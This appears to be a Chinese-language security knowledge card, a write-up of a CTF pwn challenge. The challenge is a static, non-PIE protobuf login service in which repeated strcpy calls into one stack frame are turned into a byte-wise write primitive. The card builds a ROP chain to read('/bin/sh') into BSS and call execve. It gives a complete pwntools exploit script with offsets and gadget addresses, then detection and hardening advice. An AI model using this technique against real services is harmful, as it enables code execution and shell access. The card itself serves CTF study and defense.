---
id: binary-pwn-stack-strcpy-nul-bytewise-backward-rop-protobuf-login
title: protobuf 登录字段反复 strcpy 进同一栈帧：借 NUL 终止符倒序逐 8 字节伪造完整 ROP，登录成功返回时 read 写 BSS 后 execve
type: scenario
domain: binary
path: binary/pwn/stack
technique: strcpy-nul-terminator-bytewise-backward-rop-stack
aliases:
- 祥云杯2022 protocol
- protobuf 登录 pwn
- strcpy NUL 逐字节写栈
- NUL 终止符 ROP 构造
- 倒序构造 ROP 链
- strcpy 反复拷贝栈写原语
- pbtk 提取 ctf.proto
tags:
- pwn
- stack-overflow
- strcpy
- null-terminator
- rop
- protobuf
- pbtk
- static-linking
- no-pie
- ctf
- linux
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V715
  verified_at: '2026-11-14T01:31:32+08:00'
  notes: 已对照原文与 24 张截图核对：v12/v13 缓冲区 rbp-0x240/rbp-0x140、返回偏移 0x148/0x248、p1/p2 的 8 条递减清零+3 字节写入、gadget 0x404982/0x588bbe/0x40454f/0x5bdb8a、read(0,bss,0x50)+execve 链序均与原文 exp 及 img15 调试输出一致；img15 显示 Login Success 后进入交互 shell。未验证点：原文未贴 protocol 二进制 checksec 截图，静态/非 PIE/无 canary 由 0x400000 固定基址、sig-database libc 签名流程与 PoC 成功反推；PoC 未本机复跑。
---

## 一句话结论

当程序把消息里的字符串用 `strcpy` 反复复制进同一个定长栈缓冲区、且认证失败后循环不退出时，`strcpy` 的「遇 `\x00` 截断、末尾补一个 `\x00`」可以当作**按字节寻址的栈写原语**：对目标 8 字节槽位先发 8 条长度递减的消息把槽位清零，再发一条长度恰好到该槽位、后跟 1~3 字节地址的消息，就写入一个完整地址（高字节全 0）；从高地址往低地址逐槽处理即可拼出整条 ROP 链。本例是 protobuf 登录题，用户名/密码缓冲区在 `rbp-0x140`/`rbp-0x240`，返回地址偏移 `0x148`，链尾 `read(0,bss,0x50)` 接收随后发送的 `/bin/sh` 再 `execve(bss,0,0)` 拿 shell。

## 原理

- **目标与协议**：4.3 MB 的 stripped 静态链接 C++ ELF（非 PIE，基址 `0x400000`），链入 libprotobuf。主循环每次 `read(0, buf, 4096)` 后 `ParseFromString` 解析 `ctf.pwn { optional bytes username = 1; optional bytes password = 2; }`，再 `strcpy(v13, username.c_str())`、`strcpy(v12, password.c_str())`；`v13[256]` 在 `rbp-0x140`、`v12[256]` 在 `rbp-0x240`，两条 strcpy 到返回地址的偏移分别是 `0x148`、`0x248`。
- **为什么能反复写**：用户名或密码不是 `admin` 时打印 `Login Fail!` 后 `continue`，函数不返回；同一栈帧在整个循环期间不变，所以攻击者可以发任意多条消息、反复覆盖同一段栈内存。最后发一条正常的 `admin/admin` 登录成功，函数返回——这就是链的触发点。
- **为什么 strcpy 变成写原语**：`strcpy` 从源串开头复制到第一个 `\x00`（不含）并在目标末尾写一个 `\x00`。发送用户名长度为 `L` 的消息，效果是「把缓冲区前 `L` 字节写成 `a`，第 `L` 字节写成 `\x00`」。单看是截断，配上循环就成了精确到字节的写。
- **清零一个 8 字节槽（p2）**：对槽起始偏移 `off`，依次发送长度 `off+7, off+6, …, off` 的 8 条消息，8 个 `\x00` 从高到低把 `[off, off+8)` 全部写 0。返回地址这类高 5 字节本就为 0 的槽，清零是写完整地址的前提。
- **写入一个地址（p1）**：先做与 p2 相同的 8 条清零，再发长度 `off`、后跟目标地址低 3 字节的消息。strcpy 先写 `off` 个 `a`，再写 3 字节地址，最后在 `off+3` 补 `\x00`；由于槽的高 5 字节已被清零，整个 8 字节槽等于零扩展后的 3 字节地址。本例是静态非 PIE，所有 gadget 都在 `0x400000–0x5bffff` 区间，3 字节足够表达。
- **为什么必须倒序（从高地址到低地址）**：每条消息的 strcpy 都从缓冲区开头重写，写到长度为止。先写低地址槽、再写高地址槽时，后一条长拷贝会把低地址槽整段覆盖成 `a`；反过来先写高槽，后续短拷贝够不到高槽，已写内容就保住了。文章强调「构造函数的时候要倒着写」正是这个原因。
- **地址字节的约束**：`strcpy` 在第一个 `\x00` 处停止，所以用来写的地址字节不能含 `0x00`；本例选用的 gadget（如 `0x404982`、`0x588bbe`、`0x40454f`、`0x5bdb8a`）低 3 字节恰好都无零。若目标地址含零字节，只能换 gadget 或改两次写策略。
- **收尾链**：`pop rdi; 0` → `pop rsi; bss` → `pop rdx; 0x50` → `syscall`，即 `read(0, bss, 0x50)`，把触发消息之后发送的 `/bin/sh\x00` 读进 bss；再 `pop rax; 0x3b` → `pop rdi; bss` → `pop rsi; 0` → `pop rdx; 0` → `syscall`，即 `execve("/bin/sh", NULL, NULL)`。`/bin/sh` 不放进链里，是因为静态二进制里未必有可用的现成字符串，而 `read` 顺带把后续原始字节读进来。

## 触发条件

- 目标从网络/标准输入接收结构化消息（protobuf 等），消息字段最终进入 `strcpy`/`sprintf` 等无边界复制到定长栈缓冲区；
- 漏洞函数在认证失败分支循环、不退出，使攻击者可反复发送消息覆盖同一栈帧，成功分支作为触发返回；
- 二进制非 PIE 或已知基址，使 gadget 地址高位为 0、可用少量无 `\x00` 字节表达；
- 目标地址的待写字节不含 `0x00`（否则 `strcpy` 提前截断），或能换 gadget/写策略规避；
- 能构造目标可解析的合法消息（可从二进制恢复 `.proto`，或手工拼 protobuf 字节）。

## 利用步骤

1. **判型与逆向**：`checksec`/`file` 确认静态链接、非 PIE、无 canary；字符串中出现 `ctf.proto`、protobuf 头文件路径说明协议是 protobuf；用 `strings -tx pwn | grep GCC` 读出编译环境，按 libc 版本导入 FLIRT 签名（见关联卡）后，`sub_*` 会恢复成 `memset/read/strcpy` 等名字，便于定位主循环与两处 strcpy。
2. **恢复协议**：用 pbtk 的 `extractors/from_binary.py ./pwn outdir` 从二进制提取 `ctf.proto`，`protoc --python_out=./ ctf.proto` 生成 `ctf_pb2.py`；若运行时报 `Descriptors cannot be created directly`，是 protobuf 4.x 与旧生成代码不兼容，降级 `pip install protobuf==3.19.0`（或设 `PROTOCOL_BUFFERS_PYTHON_IMPLEMENTATION=python` 用纯 Python 解析）。
3. **确认偏移**：按反编译栈布局或 pattern 得到用户名缓冲区到返回地址的偏移（本例 `0x148`），并确认失败分支继续循环、成功分支返回。
4. **实现写原语**：`zero8(off)` 发 8 条长度递减消息；`write_slot(off, val)` 先清零、再发 `b'a'*off + p64(val).rstrip(b'\x00')`，并断言这些字节不含 `\x00`。
5. **倒序铺链**：从链尾最高槽开始逐个 `write_slot`；`pop` 后的立即数、`bss` 地址、syscall 号（`0x3b`）与 read 长度（`0x50`）各占一个 8 字节槽。
6. **触发**：发送正常的 `admin/admin` 消息让登录成功、函数返回；随后立即发送 `b'/bin/sh\x00'`，由链首的 `read` 接收，`execve` 后进入交互 shell。

## PoC

```python
from pwn import *
import ctf_pb2                      # pbtk 提取 .proto 后 protoc --python_out 生成

p = process('./pwn'); elf = ELF('./pwn')
SYSCALL = next(elf.search(asm('syscall\nret')))

def send(username=b'admin', password=b'admin'):
    m = ctf_pb2.pwn(); m.username = username; m.password = password
    p.sendafter(b'Login: ', m.SerializeToString())

def zero8(off):                     # 8 条递减长度消息，把 [off, off+8) 清 0
    for i in range(8):
        send(b'a' * (off + 7 - i))

def write_slot(off, val):
    zero8(off)
    if val:
        raw = p64(val).rstrip(b'\x00')   # 0 < val < 0x1000000 且低字节无 0
        assert raw and b'\x00' not in raw
        send(b'a' * off + raw)

bss = elf.bss()
chain = [(0x148, 0x404982),          # pop rdi
         (0x150, 0),                 # rdi = 0（read 的 fd）
         (0x158, 0x588bbe),          # pop rsi
         (0x160, bss),               # rsi = bss
         (0x168, 0x40454f),          # pop rdx
         (0x170, 0x50),              # rdx = 0x50
         (0x178, SYSCALL),           # read(0, bss, 0x50)
         (0x180, 0x5bdb8a),          # pop rax
         (0x188, 0x3b),              # rax = 59
         (0x190, 0x404982),          # pop rdi
         (0x198, bss),               # rdi = bss
         (0x1a0, 0x588bbe),          # pop rsi
         (0x1a8, 0),                 # rsi = 0
         (0x1b0, 0x40454f),          # pop rdx
         (0x1b8, 0),                 # rdx = 0
         (0x1c0, SYSCALL)]           # execve(bss, 0, 0)

for off, val in reversed(chain):     # 必须从高地址往低地址写
    write_slot(off, val)

send()                               # admin/admin：登录成功 → 函数返回 → 执行 ROP
p.send(b'/bin/sh\x00')               # 被链首 read(0, bss, 0x50) 接收
p.interactive()
```

说明：偏移、gadget 地址与 `bss` 都是题目特定值，需按目标二进制重新确认；`rstrip` 写法只适用于目标值低位无 `\x00` 的情况，含零时需换 gadget 或拆成多次写。

## 变体与关联

- **变体（双缓冲区交替）**：同一函数里 `username`、`password` 两条 strcpy 分别落在 `rbp-0x140` 与 `rbp-0x240`，偏移 `0x148`/`0x248`，可任选一条构造；也可让两条缓冲区互相配合，一条写链、另一条覆盖更低位置的数据。
- **变体（PIE/地址含零）**：PIE 时先用泄露得到基址，或只做低位部分覆盖；地址字节含 `0x00` 时，可用「先写 1 字节、再借更高偏移的拷贝补字节」或换一条无零字节的 gadget。
- **变体（无循环重写机会）**：只有一次 strcpy 时本技巧退化为普通部分覆盖（NUL 截断反而限制写入），需要改用其他原语。
- **关联**：[[binary-pwn-stack-strcpy-nul-truncated-partial-rip-call-rsp]]（同样利用 strcpy 的 NUL 截断，但那张是只能覆盖低 4 字节 RIP 跳 shellcode；本卡反过来把 NUL 当写原语，逐字节拼整条链）、[[binary-pwn-stack-grpc-go-protobuf-extract-base64-fixed-buffer-orw]]（同样是 protobuf 协议恢复 + 栈溢出 ROP，pbtk 恢复 .proto 的思路一致）、[[code-analysis-reverse-linux-protobuf-c-descriptor-recovery]]（protobuf 描述符恢复）、[[binary-pwn-stack-ret2syscall-64bit-bss-binsh-execve]]（read 写 bss + execve 的收尾方式）、[[tools-ida-sig-database-libc-version-match-static-elf]]（本卡逆向阶段用到的 libc 签名恢复）。

## 检测与防御

- **代码层**：任何用户可控字符串进入固定栈缓冲区前必须做长度校验；`strcpy` 换成 `snprintf`/`strlcpy` 并在末尾显式终止；登录失败计数并退出，避免把同一栈帧无限次暴露给攻击者。
- **编译层**：开启 PIE、Stack Canary 与 FORTIFY；静态链接并不会自动关闭这些保护，本例题缺少全部三项才使逐字节写返回地址可行。
- **运行时检测**：同一连接短时间大量 `ParseFromString` 失败/登录失败，随后突然成功并返回，是这类「先铺链再正常登录触发」的强特征；进程返回地址指向二进制内 `pop`/`syscall` gadget、`execve` 参数字符串位于 bss，可作为崩溃/告警特征。
- **协议层**：对 protobuf 字段做长度上限与内容校验，禁止把 `bytes` 字段直接当 C 字符串使用；解析失败时不要保留同一栈帧继续循环。
